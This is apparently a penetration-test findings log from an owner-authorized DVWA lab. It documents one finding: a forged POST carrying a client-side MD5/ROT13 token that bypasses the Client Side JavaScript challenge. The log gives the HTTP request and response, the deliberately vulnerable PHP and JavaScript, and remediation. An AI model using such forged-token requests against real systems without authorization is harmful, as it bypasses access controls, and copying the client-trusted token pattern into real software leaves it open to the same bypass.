# Findings Log — DVWA Client Side JavaScript, Security: Low

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: Client Side JavaScript
- Security level: low
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Client-side MD5 token can be reproduced and submitted directly
- Phase: exploitation
- Status: confirmed
- Severity: medium
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/javascript/
- Timestamp: 2026-08-18T11:06:45Z
- Description: The LOW challenge trusts a hidden client-generated token derived entirely from JavaScript delivered to the user. By reproducing the same `md5(rot13("success"))` value offline and POSTing it directly, the server accepted the forged submission and returned `Well done!`.
- Evidence:
  - Command: admin authenticated through Kali curl via Burp, security set to low, then POST `/dvwa/vulnerabilities/javascript/?proof=jslow20260818` with `phrase=success&token=38581812b435834ebf84ebcc2c6424d6`
  - Output: response body contained `Well done!`
  - Request/Response:

```http
POST /dvwa/vulnerabilities/javascript/?proof=jslow20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=04veqvnugb0huj2c2gp2d0ddla; security=low
Content-Type: application/x-www-form-urlencoded

phrase=success&token=38581812b435834ebf84ebcc2c6424d6
```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<p style='color:red'>Well done!</p>
```
- Impact: Any user can bypass the intended browser-side control by recreating the token without using the page as intended.
- Remediation: Never rely on client-side code or hidden fields for security decisions. Compute and verify the challenge entirely server-side.
- Vulnerable code:

```php
// vulnerabilities/javascript/index.php
if ($phrase == "success") {
    if ($token == md5(str_rot13("success"))) {
        $message = "<p style='color:red'>Well done!</p>";
    }
}
```
```php
// vulnerabilities/javascript/source/low.php
function generate_token() {
    var phrase = document.getElementById("phrase").value;
    document.getElementById("token").value = md5(rot13(phrase));
}
```
- Why it is vulnerable: The server accepts a value that is fully derivable from attacker-controlled client code. Hidden inputs and JavaScript transformations are not security boundaries.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\javascript\index.php`; `D:\xampp\htdocs\dvwa\vulnerabilities\javascript\source\low.php`
